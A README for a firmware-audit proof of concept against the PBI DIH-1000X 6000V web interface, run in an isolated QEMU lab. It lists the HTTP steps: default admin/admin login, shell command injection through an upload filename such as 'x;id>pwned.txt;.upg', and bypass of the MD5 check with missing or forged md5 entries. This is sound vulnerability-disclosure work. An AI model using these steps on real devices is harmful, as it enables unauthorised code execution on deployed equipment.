# B04-17 — PoC and verification material (PBI DIH-1000X, 6000V 1.1.1.5-b1)

Laboratory use only: everything here runs against an isolated QEMU guest on this server.

## End-to-end reproduction (one VM, about one minute)

```sh
cd ~/FirmwareUpdateAudit/cve_reports/PBI/DIH-1000X__B04-17
bash poc/reproduce.sh "~/FirmwareUpdateAudit/downloads/batch_04/pbi/1000X-1.1.1.5-b1-20220512(1).upg" _work/rerun _work/rerun_out
```

Steps: `unpack_upg.py` (parses the `.upg` container with the standard library, unpacks the six
`*.tar.xz`) → `mk_poc_upg.py` (builds the PoC packages) → `emu/build.sh` (installs the vendor tree at
the paths `upgrade.sh` uses and builds an initramfs from the Codex recipe: Ubuntu jammy kvm kernel,
bionic user space, MySQL 5.7, downloaded from the Tsinghua mirror and verified) →
`emu/run_poc.py` + `poc.py` (boots the VM with KVM, drives the HTTP PoC, dumps the guest evidence over
the serial console, powers off). Results: `<outdir>/transcript.txt`, `<outdir>/evidence.txt`,
`<outdir>/unauth_upgrade.raw`, `<outdir>/console.log`, `<outdir>/run.json`.
`ACCEL=tcg` selects TCG instead of KVM.

## HTTP PoC only (`poc.py`)

```sh
python3 poc.py --host 127.0.0.1 --port <hostfwd port> --pocdir poc/crafted --out transcript.txt
```

1. anonymous `POST /upgrade.do` (`path=/usr/local/upgrades/bootpoc`) — refused by `UserInterceptor`
2. `POST /login.do?loginType=0` with the factory-default account `admin` / `admin`
3. `POST /uploadUpgradeFile.do?type=1`, multipart part `upgardeFile`, **filename**
   `x;id>pwned.txt;.upg` and `x;id>${HOME}pbi_pwned2.txt;.upg` → shell command injection
4. upload `B_nomd5.upg` as `evil_nomd5.upg` (no `md5` entry) → accepted
5. upload `C_forged_md5.upg` as `evil_md5.upg` (attacker-computed `md5` entry) → accepted
6. upload `D_bad_md5.upg` as `evil_badmd5.upg` (wrong `md5` entry, control) → "MD5 checkout failure"
7. `POST /upgrade.do` for the three packages and for the pre-seeded `bootpoc` directory
8. `GET /getSystemInfo.do` lists the registered packages (`upgradeInfos`)

## Crafted packages (`crafted/`, built by `mk_poc_upg.py`)

Container layout read by `UpgradeFileDecodeUtils.decodeFiles` (little-endian):
`[u32 ver_len][version][u32 count]` then per entry `[u8 type][u32 dir_len][dir][u32 name_len][name][u64 size][data]`.

| File | version | entries | Purpose |
|---|---|---|---|
| `A_inject.upg` | 9.9.9 | `upgrade.sh` (benign, padded) | content irrelevant for the filename injection |
| `A2_inject.upg` | 9.9.8 | same | second injection filename |
| `B_nomd5.upg` | 9.9.10 | `upgrade.sh` | no `md5` entry → the check in `uploadFile()` is skipped |
| `C_forged_md5.upg` | 9.9.11 | `upgrade.sh`, `md5` | `md5` = `md5(md5(upgrade.sh).digest()).hexdigest()`, the value `generateMD5File()` computes |
| `D_bad_md5.upg` | 9.9.12 | `upgrade.sh`, `md5` | control: `md5` = 32 zeros |

Each package is 16 KiB because `maxInMemorySize` is 10240 in `6000V-servlet.xml`: by reading the bytecode,
a smaller upload would stay in memory and `decodeFiles()` would fail on `checkcast FileInputStream`
(caught by the handler at offset 640, which still answers `validateUploadFile(1)`; not tested). The PoC
`upgrade.sh` writes one marker file and exits.

## Static material

- `evidence/disasm/*.txt` — listings of the vendor classes made with `jdis.py` (own class-file
  disassembler, no JDK on the host): bytecode offsets, constant-pool references, source line numbers
  from `LineNumberTable`. Regenerate with `bash dis_all.sh <6000V/WEB-INF/classes> <outdir>`.
- `evidence/1_*.txt`, `2_*.txt`, `3_*.txt` — the byte ranges shown in `image/1..3.png`;
  `evidence/4_*.txt`, `5_*.txt` — the transcript/evidence lines shown in `image/4_emulation.png`,
  `image/5_emulation.png` (`make_shots.py` regenerates all five images from the originals).
- `vendor_md5_test.py` — tries the plain schemes on the genuine `md5` entry (`930a15da…`): none match.
- `evidence/disasm/CommonsMultipartFile_spring-web-4.3.4.txt` — the Spring method that strips the
  directory part of the upload filename (from the firmware's own jar).
- `make_shots.py` — regenerates the five report images from the archived run:
  `python3 -I poc/make_shots.py --dis poc/evidence/disasm --run emulation_evidence/report_run/final --image image --ev poc/evidence`
